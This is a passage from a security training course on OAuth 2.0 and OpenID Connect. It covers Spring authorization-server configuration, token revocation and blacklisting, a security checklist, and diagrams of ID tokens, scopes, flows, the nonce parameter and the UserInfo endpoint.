            .clientAuthenticationMethod(ClientAuthenticationMethod.NONE)
            .authorizationGrantType(AuthorizationGrantType.AUTHORIZATION_CODE)
            .authorizationGrantType(AuthorizationGrantType.REFRESH_TOKEN)
            .redirectUri("https://spa.example.com/callback")
            .scope(OidcScopes.OPENID)
            .scope(OidcScopes.PROFILE)
            .scope("api:read")
            .tokenSettings(TokenSettings.builder()
                .accessTokenTimeToLive(Duration.ofMinutes(5))  // Shorter for public clients
                .refreshTokenTimeToLive(Duration.ofHours(24))
                .reuseRefreshTokens(false)
                .build())
            .clientSettings(ClientSettings.builder()
                .requireAuthorizationConsent(true)
                .requireProofKey(true)  // PKCE required!
                .build())
            .build();
        
        // Machine-to-machine client
        RegisteredClient serviceClient = RegisteredClient.withId(UUID.randomUUID().toString())
            .clientId("backend-service")
            .clientSecret(passwordEncoder.encode("service-secret"))
            .clientAuthenticationMethod(ClientAuthenticationMethod.CLIENT_SECRET_BASIC)
            .authorizationGrantType(AuthorizationGrantType.CLIENT_CREDENTIALS)
            .scope("api:read")
            .scope("api:write")
            .scope("api:admin")
            .tokenSettings(TokenSettings.builder()
                .accessTokenTimeToLive(Duration.ofHours(1))
                .build())
            .build();
        
        return new InMemoryRegisteredClientRepository(webClient, spaClient, serviceClient);
    }
    
    @Bean
    public JWKSource<SecurityContext> jwkSource() {
        KeyPair keyPair = generateRsaKey();
        RSAPublicKey publicKey = (RSAPublicKey) keyPair.getPublic();
        RSAPrivateKey privateKey = (RSAPrivateKey) keyPair.getPrivate();
        
        RSAKey rsaKey = new RSAKey.Builder(publicKey)
            .privateKey(privateKey)
            .keyID(UUID.randomUUID().toString())
            .build();
        
        JWKSet jwkSet = new JWKSet(rsaKey);
        return new ImmutableJWKSet<>(jwkSet);
    }
    
    private static KeyPair generateRsaKey() {
        try {
            KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
            keyPairGenerator.initialize(2048);
            return keyPairGenerator.generateKeyPair();
        } catch (Exception ex) {
            throw new IllegalStateException(ex);
        }
    }
    
    @Bean
    public JwtDecoder jwtDecoder(JWKSource<SecurityContext> jwkSource) {
        return OAuth2AuthorizationServerConfiguration.jwtDecoder(jwkSource);
    }
    
    @Bean
    public AuthorizationServerSettings authorizationServerSettings() {
        return AuthorizationServerSettings.builder()
            .issuer("https://auth.example.com")
            .build();
    }
    
    @Bean
    public OAuth2TokenCustomizer<JwtEncodingContext> tokenCustomizer() {
        return context -> {
            if (context.getTokenType().equals(OAuth2TokenType.ACCESS_TOKEN)) {
                Authentication principal = context.getPrincipal();
                
                // Add custom claims
                context.getClaims().claim("custom_claim", "custom_value");
                
                // Add user roles if available
                if (principal.getPrincipal() instanceof UserDetails) {
                    UserDetails user = (UserDetails) principal.getPrincipal();
                    Set<String> roles = user.getAuthorities().stream()
                        .map(GrantedAuthority::getAuthority)
                        .collect(Collectors.toSet());
                    context.getClaims().claim("roles", roles);
                }
            }
        };
    }
}
```

---

## 7. TOKEN REVOCATION

### Revocation Implementation


```java
// Token Revocation Endpoint (RFC 7009)
@RestController
@RequestMapping("/oauth2")
public class TokenRevocationController {
    
    private final OAuth2AuthorizationService authorizationService;
    private final RegisteredClientRepository clientRepository;
    
    @PostMapping("/revoke")
    public ResponseEntity<Void> revokeToken(
            @RequestParam String token,
            @RequestParam(required = false) String token_type_hint,
            @RequestHeader("Authorization") String authorization) {
        
        // Authenticate client
        RegisteredClient client = authenticateClient(authorization);
        if (client == null) {
            return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
        }
        
        // Find and revoke token
        OAuth2Authorization authz = findAuthorization(token, token_type_hint);
        
        if (authz != null) {
            // Verify token belongs to this client
            if (!authz.getRegisteredClientId().equals(client.getId())) {
                // Don't reveal token exists - just return success
                return ResponseEntity.ok().build();
            }
            
            // Revoke by invalidating the authorization
            OAuth2Authorization invalidated = OAuth2Authorization.from(authz)
                .token(authz.getAccessToken().getToken(), 
                       metadata -> metadata.put(OAuth2Authorization.Token.INVALIDATED_METADATA_NAME, true))
                .token(authz.getRefreshToken().getToken(),
                       metadata -> metadata.put(OAuth2Authorization.Token.INVALIDATED_METADATA_NAME, true))
                .build();
            
            authorizationService.save(invalidated);
            
            log.info("Revoked tokens for client: {}, user: {}", 
                     client.getClientId(), authz.getPrincipalName());
        }
        
        // Always return 200 (don't reveal if token existed)
        return ResponseEntity.ok().build();
    }
    
    // Revoke all tokens for a user (useful for logout-everywhere, password change)
    @PostMapping("/revoke-all")
    @PreAuthorize("hasRole('ADMIN') or #userId == authentication.name")
    public ResponseEntity<Void> revokeAllUserTokens(@RequestParam String userId) {
        List<OAuth2Authorization> authorizations = 
            authorizationService.findByPrincipalName(userId);
        
        for (OAuth2Authorization authz : authorizations) {
            OAuth2Authorization invalidated = OAuth2Authorization.from(authz)
                .token(authz.getAccessToken().getToken(),
                       metadata -> metadata.put(OAuth2Authorization.Token.INVALIDATED_METADATA_NAME, true))
                .build();
            authorizationService.save(invalidated);
        }
        
        log.info("Revoked all tokens for user: {}", userId);
        return ResponseEntity.ok().build();
    }
}

// Token Blacklist for JWT (since JWTs can't be truly revoked)
@Service
public class TokenBlacklistService {
    
    private final RedisTemplate<String, String> redisTemplate;
    
    private static final String BLACKLIST_PREFIX = "token:blacklist:";
    
    /**
     * Add token to blacklist
     */
    public void blacklist(String jti, Instant expiry) {
        String key = BLACKLIST_PREFIX + jti;
        Duration ttl = Duration.between(Instant.now(), expiry);
        
        if (!ttl.isNegative()) {
            redisTemplate.opsForValue().set(key, "revoked", ttl);
        }
    }
    
    /**
     * Check if token is blacklisted
     */
    public boolean isBlacklisted(String jti) {
        return Boolean.TRUE.equals(redisTemplate.hasKey(BLACKLIST_PREFIX + jti));
    }
}

// JWT Validator that checks blacklist
public class BlacklistTokenValidator implements OAuth2TokenValidator<Jwt> {
    
    private final TokenBlacklistService blacklistService;
    
    @Override
    public OAuth2TokenValidatorResult validate(Jwt jwt) {
        String jti = jwt.getId();
        
        if (jti != null && blacklistService.isBlacklisted(jti)) {
            return OAuth2TokenValidatorResult.failure(
                new OAuth2Error("invalid_token", "Token has been revoked", null));
        }
        
        return OAuth2TokenValidatorResult.success();
    }
}
```

---

## 8. OAUTH SECURITY BEST PRACTICES SUMMARY
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH SECURITY CHECKLIST                           │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  AUTHORIZATION REQUEST:                                                 │
│  □ Always use state parameter (CSRF protection)                         │
│  □ Use PKCE for all public clients (SPAs, mobile, desktop)              │
│  □ Validate redirect_uri with exact match (no wildcards)                │
│  □ Use response_type=code (not token/implicit)                          │
│  □ Request minimum necessary scopes                                     │
│                                                                         │
│  TOKEN HANDLING:                                                        │
│  □ Short-lived access tokens (5-60 minutes)                             │
│  □ Implement refresh token rotation                                     │
│  □ Store access tokens in memory (SPA) or server-side session           │
│  □ Store refresh tokens in HttpOnly Secure SameSite cookies             │
│  □ Never put tokens in URLs                                             │
│  □ Use Authorization header (not query params)                          │
│                                                                         │
│  TOKEN VALIDATION:                                                      │
│  □ Verify signature using auth server's public key                      │
│  □ Validate issuer (iss) claim                                          │
│  □ Validate audience (aud) claim                                        │
│  □ Check expiration (exp) and not-before (nbf)                          │
│  □ Verify required scopes                                               │
│  □ Check token blacklist (for revocation)                               │
│                                                                         │
│  CLIENT CONFIGURATION:                                                  │
│  □ Use confidential clients when possible                               │
│  □ Rotate client secrets regularly                                      │
│  □ Store secrets securely (not in code/config)                          │
│  □ Register exact redirect URIs                                         │
│  □ Enable PKCE requirement for public clients                           │
│                                                                         │
│  INFRASTRUCTURE:                                                        │
│  □ HTTPS everywhere                                                     │
│  □ Secure cookie attributes (HttpOnly, Secure, SameSite)                │
│  □ CORS configured correctly                                            │
│  □ Rate limiting on token endpoints                                     │
│  □ Logging and monitoring for suspicious activity                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 12
```
□ Exact redirect_uri validation (no wildcards)
□ State parameter for CSRF prevention
□ PKCE for all public clients
□ Short-lived access tokens (15 min or less)
□ Refresh token rotation
□ Secure token storage strategy
□ Token validation on every request
□ Token revocation mechanism
□ Audit logging for all OAuth operations
□ Rate limiting on auth endpoints
□ HTTPS everywhere
```

---

## 🚫 COMMON MISTAKES
```
1. "We allow redirect_uri substrings/wildcards"
   → Exact match only! Wildcards enable redirect attacks.

2. "We skip state because PKCE protects against CSRF"
   → PKCE protects code interception, not CSRF.
   → Always use both state AND PKCE.

3. "We store tokens in localStorage for convenience"
   → XSS can steal tokens. Use memory + HttpOnly cookies.

4. "Our access tokens last 24 hours"
   → Too long! If stolen, attacker has day of access.
   → Use 5-15 minute access tokens + refresh tokens.

5. "We validate JWT signature only"
   → Must also check: iss, aud, exp, nbf, scope.

6. "We can't revoke JWTs so we don't bother"
   → Use token blacklist in Redis.
   → Short expiry reduces revocation need.

7. "We trust the client_id in the token"
   → Validate token was issued to THIS client.
   → Check aud claim matches your service.
```

---

# SESSION 13: OPENID CONNECT (OIDC) OAuth 2.0 + Identity - The Complete Authentication Solution

## 1. OAUTH 2.0 vs OPENID CONNECT

### The Key Difference

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  OAUTH 2.0 vs OPENID CONNECT                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                      OAUTH 2.0                                  │    │
│  │                      ─────────                                  │    │
│  │                                                                 │    │
│  │  PURPOSE: Delegated Authorization                               │    │
│  │  QUESTION: "What can this app do on behalf of the user?"        │    │
│  │  OUTPUT: Access Token                                           │    │
│  │                                                                 │    │
│  │  Access Token says:                                             │    │
│  │  ┌─────────────────────────────────────────────────────────┐    │    │
│  │  │  "Bearer of this token can read calendar data"          │    │    │
│  │  │  "Scopes: calendar:read, calendar:write"                │    │    │
│  │  │  "Expires: 2024-01-15T12:00:00Z"                        │    │    │
│  │  │                                                         │    │    │
│  │  │  ❓ WHO is the user? UNKNOWN!                           │    │     │
│  │  └─────────────────────────────────────────────────────────┘    │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                              +                                          │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                      OPENID CONNECT                             │    │
│  │                      ──────────────                             │    │
│  │                                                                 │    │
│  │  PURPOSE: Authentication (Identity)                             │    │
│  │  QUESTION: "WHO is this user?"                                  │    │
│  │  OUTPUT: ID Token (+ Access Token)                              │    │
│  │                                                                 │    │
│  │  ID Token says:                                                 │    │
│  │  ┌─────────────────────────────────────────────────────────┐    │    │
│  │  │  "This is user: alice@example.com"                      │    │    │
│  │  │  "Subject ID: 12345"                                    │    │    │
│  │  │  "Name: Alice Smith"                                    │    │    │
│  │  │  "Authenticated at: 2024-01-15T11:30:00Z"               │    │    │
│  │  │  "Authenticated by: Google"                             │    │    │
│  │  │                                                         │    │    │
│  │  │  ✅ IDENTITY CONFIRMED!                                 │    │    │ 
│  │  └─────────────────────────────────────────────────────────┘    │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                              =                                          │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  OIDC = OAuth 2.0 + Identity Layer                              │   │
│  │                                                                 │   │
│  │  Everything OAuth has:                                          │   │
│  │  ✓ Authorization endpoint                                       │   │
│  │  ✓ Token endpoint                                               │   │
│  │  ✓ Access tokens                                                │   │
│  │  ✓ Refresh tokens                                               │   │
│  │  ✓ Scopes                                                       │   │
│  │                                                                 │   │
│  │  PLUS identity features:                                        │   │
│  │  + ID Token (JWT with user identity)                            │   │
│  │  + UserInfo endpoint                                            │   │
│  │  + Standard claims (sub, email, name, etc.)                     │   │
│  │  + Standard scopes (openid, profile, email)                     │   │
│  │  + Discovery endpoint                                           │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### When to Use Which

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  DECISION GUIDE                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  USE OAUTH 2.0 (without OIDC) when:                                     │
│  ────────────────────────────────────                                   │
│  • You need to ACCESS user's resources (calendar, files, etc.)          │
│  • You DON'T need to know who the user is                               │
│  • Machine-to-machine communication                                     │
│  • Example: "Allow Calendly to read my Google Calendar"                 │
│                                                                         │
│                                                                         │
│  USE OPENID CONNECT when:                                               │
│  ──────────────────────────                                             │
│  • You need to AUTHENTICATE users ("Login with X")                      │
│  • You need user IDENTITY (name, email, profile)                        │
│  • Single Sign-On (SSO)                                                 │
│  • Example: "Login with Google to access my account"                    │
│                                                                         │
│                                                                         │
│  USE BOTH when:                                                         │
│  ────────────────                                                       │
│  • You need to authenticate AND access resources                        │
│  • Example: "Login with Google AND let app access my Calendar"          │
│                                                                         │
│                                                                         │
│  COMMON MISTAKE:                                                        │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  ❌ Using OAuth access token to determine user identity         │   │
│  │     (access token is for authorization, not identification)     │   │
│  │                                                                 │   │
│  │  ✅ Using OIDC ID token for user identity                       │   │
│  │     (ID token explicitly contains user identity claims)         │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 2. ID TOKEN DEEP DIVE

### ID Token Structure

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ID TOKEN STRUCTURE                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ID Token = JWT (JSON Web Token)                                        │
│  Format: header.payload.signature (Base64URL encoded)                   │
│                                                                         │
│                                                                         │
│  EXAMPLE ID TOKEN:                                                      │
│  eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IjEyMzQ1In0.               │
│  eyJpc3MiOiJodHRwczovL2FjY291bnRzLmdvb2dsZS5jb20iLCJzdWIiOiIxMDk4NzY1   │
│  NDMyMSIsImF1ZCI6Im15YXBwLmV4YW1wbGUuY29tIiwiZXhwIjoxNzA1MzE4MDAwLCJp   │
│  YXQiOjE3MDUzMTQ0MDAsIm5vbmNlIjoiYWJjMTIzIiwiZW1haWwiOiJhbGljZUBleGFt   │
│  cGxlLmNvbSIsImVtYWlsX3ZlcmlmaWVkIjp0cnVlLCJuYW1lIjoiQWxpY2UgU21pdGgi   │
│  fQ.                                                                    │
│  [signature bytes]                                                      │
│                                                                         │
│                                                                         │
│  DECODED:                                                               │
│                                                                         │
│  HEADER:                                                                │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  {                                                              │    │
│  │    "alg": "RS256",      // Signing algorithm                    │    │
│  │    "typ": "JWT",        // Token type                           │    │
│  │    "kid": "12345"       // Key ID (which key signed this)       │    │
│  │  }                                                              │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  PAYLOAD (Claims):                                                      │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  {                                                              │    │
│  │    // REQUIRED CLAIMS                                           │    │
│  │    "iss": "https://accounts.google.com",  // Issuer             │    │
│  │    "sub": "10987654321",                  // Subject (user ID)  │    │
│  │    "aud": "myapp.example.com",            // Audience (your app)│    │
│  │    "exp": 1705318000,                     // Expiration time    │    │
│  │    "iat": 1705314400,                     // Issued at time     │    │
│  │                                                                 │    │
│  │    // CONDITIONAL CLAIMS                                        │    │
│  │    "nonce": "abc123",          // Replay protection             │    │
│  │    "auth_time": 1705314300,    // When user authenticated       │    │
│  │    "acr": "urn:mace:...",      // Authentication context class  │    │
│  │    "amr": ["pwd", "mfa"],      // Authentication methods        │    │
│  │    "azp": "myapp.example.com", // Authorized party              │    │
│  │                                                                 │    │
│  │    // STANDARD CLAIMS (from profile, email scopes)              │    │
│  │    "email": "alice@example.com",                                │    │
│  │    "email_verified": true,                                      │    │
│  │    "name": "Alice Smith",                                       │    │
│  │    "given_name": "Alice",                                       │    │
│  │    "family_name": "Smith",                                      │    │
│  │    "picture": "https://example.com/alice.jpg"                   │    │
│  │  }                                                              │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  SIGNATURE:                                                             │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  RS256(base64(header) + "." + base64(payload), privateKey)      │    │
│  │                                                                 │    │
│  │  Verified using provider's public key (from JWKS endpoint)      │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ID Token vs Access Token

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  ID TOKEN vs ACCESS TOKEN                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌────────────────────────┬─────────────────────────────────────────┐   │
│  │                        │                                         │   │
│  │       ID TOKEN         │         ACCESS TOKEN                    │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Purpose                │ Purpose                                 │   │
│  │ Prove user identity    │ Access protected resources              │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Audience               │ Audience                                │   │
│  │ YOUR application       │ Resource server (API)                   │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Format                 │ Format                                  │   │
│  │ Always JWT             │ JWT or opaque string                    │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Contains               │ Contains                                │   │
│  │ User identity claims   │ Scopes/permissions                      │   │
│  │ (sub, email, name)     │ (calendar:read, etc.)                   │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Should be sent to      │ Should be sent to                       │   │
│  │ NOWHERE (kept by app)  │ Resource server (API)                   │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Lifetime               │ Lifetime                                │   │
│  │ Short (minutes)        │ Short (minutes to hours)                │   │
│  │ Validated once         │ Validated on every request              │   │
│  │                        │                                         │   │
│  ├────────────────────────┼─────────────────────────────────────────┤   │
│  │ Security               │ Security                                │   │
│  │ ❌ Never send to API   │ ✅ Send to API                          │  │
│  │ ❌ Never use for authz │ ✅ Use for authorization                │  │
│  │                        │                                         │   │
│  └────────────────────────┴─────────────────────────────────────────┘   │
│                                                                         │
│                                                                         │
│  ⚠️ COMMON MISTAKES:                                                    │
│                                                                         │
│  ❌ Sending ID token to API as bearer token                             │
│     → ID token is for YOUR app, not APIs                                │
│                                                                         │
│  ❌ Using access token to determine user identity                       │
│     → Access token may not contain user info                            │
│                                                                         │
│  ❌ Validating ID token on resource server                              │
│     → Resource server validates ACCESS token                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 3. OIDC SCOPES AND CLAIMS

### Standard Scopes

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OIDC STANDARD SCOPES                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SCOPE: openid (REQUIRED for OIDC!)                                     │
│  ─────────────────────────────────                                      │
│  • Indicates this is an OIDC authentication request                     │
│  • Without this, it's just OAuth (no ID token!)                         │
│  • Claims returned: sub (subject identifier)                            │
│                                                                         │
│                                                                         │
│  SCOPE: profile                                                         │
│  ─────────────────                                                      │
│  Claims returned:                                                       │
│  • name - Full name                                                     │
│  • family_name - Last name                                              │
│  • given_name - First name                                              │
│  • middle_name - Middle name                                            │
│  • nickname - Casual name                                               │
│  • preferred_username - Preferred username                              │
│  • profile - Profile page URL                                           │
│  • picture - Profile photo URL                                          │
│  • website - Website URL                                                │
│  • gender - Gender                                                      │
│  • birthdate - Birthday (YYYY-MM-DD)                                    │
│  • zoneinfo - Time zone (e.g., "America/New_York")                      │
│  • locale - Locale (e.g., "en-US")                                      │
│  • updated_at - Last profile update timestamp                           │
│                                                                         │
│                                                                         │
│  SCOPE: email                                                           │
│  ────────────────                                                       │
│  Claims returned:                                                       │
│  • email - Email address                                                │
│  • email_verified - Boolean, whether email is verified                  │
│                                                                         │
│                                                                         │
│  SCOPE: address                                                         │
│  ──────────────────                                                     │
│  Claims returned:                                                       │
│  • address - JSON object with:                                          │
│    - formatted - Full mailing address                                   │
│    - street_address - Street                                            │
│    - locality - City                                                    │
│    - region - State/province                                            │
│    - postal_code - ZIP code                                             │
│    - country - Country                                                  │
│                                                                         │
│                                                                         │
│  SCOPE: phone                                                           │
│  ────────────────                                                       │
│  Claims returned:                                                       │
│  • phone_number - Phone number (e.g., "+1-555-555-5555")                │
│  • phone_number_verified - Boolean                                      │
│                                                                         │
│                                                                         │
│  SCOPE: offline_access                                                  │
│  ────────────────────────                                               │
│  • Requests a refresh token                                             │
│  • Allows app to access resources when user is not present              │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Claims in Detail

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OIDC CLAIMS REFERENCE                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  REQUIRED ID TOKEN CLAIMS:                                              │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │ Claim  │ Description                        │ Example            │   │
│  ├────────┼────────────────────────────────────┼────────────────────┤   │
│  │ iss    │ Issuer (IdP URL)                   │ "https://google.com"│  │
│  │ sub    │ Subject (unique user ID)           │ "10987654321"      │   │
│  │ aud    │ Audience (your client_id)          │ "myapp123"         │   │
│  │ exp    │ Expiration (Unix timestamp)        │ 1705318000         │   │
│  │ iat    │ Issued at (Unix timestamp)         │ 1705314400         │   │
│  └────────┴────────────────────────────────────┴────────────────────┘   │
│                                                                         │
│  IMPORTANT: sub claim                                                   │
│  ──────────────────────                                                 │
│  • UNIQUE identifier for user at this provider                          │
│  • STABLE - doesn't change (unlike email which can change)              │
│  • Use sub + iss to uniquely identify users globally                    │
│  • Example: sub="12345" from Google ≠ sub="12345" from Microsoft        │
│                                                                         │
│  ⚠️ DON'T use email as primary identifier!                             │
│     - User might change email                                           │
│     - Same email might exist at different providers                     │
│     - Use sub claim instead                                             │
│                                                                         │
│                                                                         │
│  CONDITIONAL CLAIMS:                                                    │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │ Claim     │ When Present                    │ Purpose            │   │
│  ├───────────┼─────────────────────────────────┼────────────────────┤   │
│  │ nonce     │ If sent in auth request         │ Replay protection  │   │
│  │ auth_time │ If max_age requested            │ When user authed   │   │
│  │ acr       │ If acr_values requested         │ Auth strength      │   │
│  │ amr       │ Optionally                      │ Auth methods used  │   │
│  │ azp       │ If aud has multiple values      │ Authorized party   │   │
│  └───────────┴─────────────────────────────────┴────────────────────┘   │
│                                                                         │
│                                                                         │
│  EXAMPLE amr (Authentication Method Reference):                         │
│  • "pwd" - Password                                                     │
│  • "mfa" - Multi-factor authentication                                  │
│  • "otp" - One-time password                                            │
│  • "hwk" - Hardware key                                                 │
│  • "sms" - SMS verification                                             │
│  • "face" - Facial recognition                                          │
│  • "fpt" - Fingerprint                                                  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 4. OIDC FLOWS

### Authorization Code Flow (Recommended)

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  OIDC AUTHORIZATION CODE FLOW                           │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Same as OAuth 2.0 Authorization Code, but:                             │
│  • Must include scope=openid                                            │
│  • Returns ID Token along with Access Token                             │
│  • Should include nonce parameter                                       │
│                                                                         │
│                                                                         │
│   ┌──────────┐        ┌──────────┐        ┌──────────┐                 │
│   │   User   │        │  Client  │        │   IdP    │                 │
│   │ (Browser)│        │ (Your App)│       │ (Google) │                 │
│   └────┬─────┘        └────┬─────┘        └────┬─────┘                 │
│        │                   │                   │                        │
│        │ 1. Click "Login   │                   │                        │
│        │    with Google"   │                   │                        │
│        │──────────────────►│                   │                        │
│        │                   │                   │                        │
│        │ 2. Redirect to IdP                    │                        │
│        │◄──────────────────│                   │                        │
│        │   /authorize?                         │                        │
│        │   response_type=code&                 │                        │
│        │   client_id=xxx&                      │                        │
│        │   redirect_uri=xxx&                   │                        │
│        │   scope=openid profile email&  ← OIDC scopes!                 │
│        │   state=abc123&                       │                        │
│        │   nonce=xyz789                  ← Replay protection!          │
│        │                   │                   │                        │
│        │ 3-7. User authenticates at IdP        │                        │
│        │       (same as OAuth)                 │                        │
│        │                   │                   │                        │
│        │ 8. Redirect with code                 │                        │
│        │◄──────────────────────────────────────│                        │
│        │                   │                   │                        │
│        │ 9. POST /token    │                   │                        │
│        │                   │──────────────────►│                        │
│        │                   │                   │                        │
│        │                   │ 10. Token Response│                        │
│        │                   │◄──────────────────│                        │
│        │                   │ {                 │                        │
│        │                   │  "access_token",  │                        │
│        │                   │  "id_token",  ← ID TOKEN (OIDC!)          │
│        │                   │  "refresh_token", │                        │
│        │                   │  "token_type",    │                        │
│        │                   │  "expires_in"     │                        │
│        │                   │ }                 │                        │
│        │                   │                   │                        │
│        │                   │ 11. Validate ID Token                      │
│        │                   │     - Verify signature                     │
│        │                   │     - Check iss, aud, exp                  │
│        │                   │     - Verify nonce matches                 │
│        │                   │                   │                        │
│        │ 12. Logged in!    │                   │                        │
│        │◄──────────────────│                   │                        │
│        │   Welcome, Alice! │                   │                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The Nonce Parameter

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      NONCE PARAMETER                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  nonce = Number used ONCE                                               │
│                                                                         │
│  PURPOSE: Prevent ID token replay attacks                               │
│                                                                         │
│  ATTACK WITHOUT NONCE:                                                  │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  1. Attacker intercepts a valid ID token                        │   │
│  │  2. Later, attacker presents same ID token to your app          │   │
│  │  3. Your app accepts it (it's valid, not expired)               │   │
│  │  4. Attacker is logged in as victim!                            │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  PROTECTION WITH NONCE:                                                 │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  1. Your app generates random nonce: "xyz789"                   │   │
│  │  2. Stores in session: session.nonce = "xyz789"                 │   │
│  │  3. Sends in auth request: /authorize?...&nonce=xyz789          │   │
│  │  4. IdP includes nonce in ID token: {"nonce": "xyz789", ...}    │   │
│  │  5. Your app validates: id_token.nonce == session.nonce ?       │   │
│  │  6. If match → accept. If not → reject!                         │   │
│  │                                                                 │   │
│  │  Attacker's old ID token has different/old nonce → rejected!    │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│                                                                         │
│  IMPORTANT:                                                             │
│  • nonce is REQUIRED for Implicit flow (ID token in URL)               │
│  • nonce is RECOMMENDED for Authorization Code flow                     │
│  • nonce must be unpredictable (cryptographically random)               │
│  • nonce should be one-time use                                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Hybrid Flow

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OIDC HYBRID FLOW                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Returns some tokens from authorization endpoint,                       │
│  others from token endpoint                                             │
│                                                                         │
│  RESPONSE_TYPE OPTIONS:                                                 │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │ response_type       │ From /authorize    │ From /token          │   │
│  ├─────────────────────┼────────────────────┼──────────────────────┤   │
│  │ code                │ code               │ access, id, refresh  │   │
│  │ id_token            │ id_token           │ -                    │   │
│  │ id_token token      │ id_token, access   │ -                    │   │
│  │ code id_token       │ code, id_token     │ access, refresh      │   │
│  │ code token          │ code, access       │ access, id, refresh  │   │
│  │ code id_token token │ code, id, access   │ access, refresh      │   │
│  └─────────────────────┴────────────────────┴──────────────────────┘   │
│                                                                         │
│                                                                         │
│  MOST COMMON: code id_token                                             │
│  ────────────────────────────                                           │
│  • ID token returned immediately (faster user feedback)                 │
│  • Code exchanged for access token (for API calls)                      │
│                                                                         │
│                                                                         │
│  SECURITY NOTE:                                                         │
│  When ID token returned in URL fragment, must verify:                   │
│  • c_hash (code hash) - if code also returned                          │
│  • at_hash (access token hash) - if access token also returned          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 5. USERINFO ENDPOINT

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      USERINFO ENDPOINT                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Endpoint to get additional user claims using access token              │
│                                                                         │
│  WHY USE IT?                                                            │
│  • ID token might not have all claims (to keep it small)                │
│  • Get fresh data (ID token claims are from auth time)                  │
│  • Some providers limit ID token claims                                 │
│                                                                         │
│                                                                         │
│  REQUEST:                                                               │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  GET /userinfo HTTP/1.1                                         │   │
│  │  Host: accounts.google.com                                      │   │
│  │  Authorization: Bearer ya29.access_token_here                   │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  RESPONSE:                                                              │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  {                                                              │   │
│  │    "sub": "10987654321",                                        │   │
│  │    "name": "Alice Smith",                                       │   │
│  │    "given_name": "Alice",                                       │   │
│  │    "family_name": "Smith",                                      │   │
│  │    "picture": "https://lh3.google.../photo.jpg",                │   │
│  │    "email": "alice@example.com",                                │   │
│  │    "email_verified": true,                                      │   │
│  │    "locale": "en"                                               │   │
│  │  }                                                              │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│                                                                         │
│  IMPORTANT:                                                             │
